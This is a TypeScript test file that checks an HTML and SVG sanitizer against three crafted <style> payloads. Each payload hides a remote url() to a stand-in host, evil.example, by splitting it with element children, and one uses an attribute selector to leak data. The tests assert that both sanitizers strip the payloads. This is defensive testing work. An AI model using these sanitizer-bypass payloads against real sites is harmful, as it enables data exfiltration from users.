import { describe, expect, it } from 'vitest';

import { sanitizeHtml, sanitizeSvg } from './sanitize.js';

const SVG = 'xmlns="http://www.w3.org/2000/svg"';

/** The two forms of #351 finding 3, inside an `<svg>`. */
const ATTACKS = [
  [
    'a removed child joining a remote url()',
    '<style>a[href*="k=a"]{background:u<foreignObject>x</foreignObject>rl(https://evil.example/leak)}</style>',
  ],
  [
    'a kept child hiding a remote url() from the check',
    '<style>a{background:url(<title>/x</title>https://evil.example/a)}</style>',
  ],
  [
    'a removed child splitting the scheme',
    '<style>p{background:url(htt<script>x</script>ps://evil.example/a)}</style>',
  ],
] as const;

describe('a <style> with element children', () => {
  it.each(ATTACKS)(
    'sanitizeHtml removes one with %s',
    {
      meta: {
        harm: 'access',
        catches:
          'A style element hides a script that runs when the document is opened.',
      },
    },
    (_name, style) => {
      const out = sanitizeHtml(`<svg>${style}<rect></rect></svg><p>x</p>`);
      expect(out).toBe('<svg><rect></rect></svg><p>x</p>');
      expect(out).not.toContain('evil.example');
    },
  );

  it.each(ATTACKS)(
    'sanitizeSvg removes one with %s',
    {
      meta: {
        harm: 'access',
        catches:
          'A style element in a drawing hides a script that runs when it is opened.',
      },
    },
    (_name, style) => {
      const out = sanitizeSvg(`<svg ${SVG}>${style}<rect/></svg>`);
      expect(out).toBe(`<svg ${SVG}><rect/></svg>`);
    },
  );
});
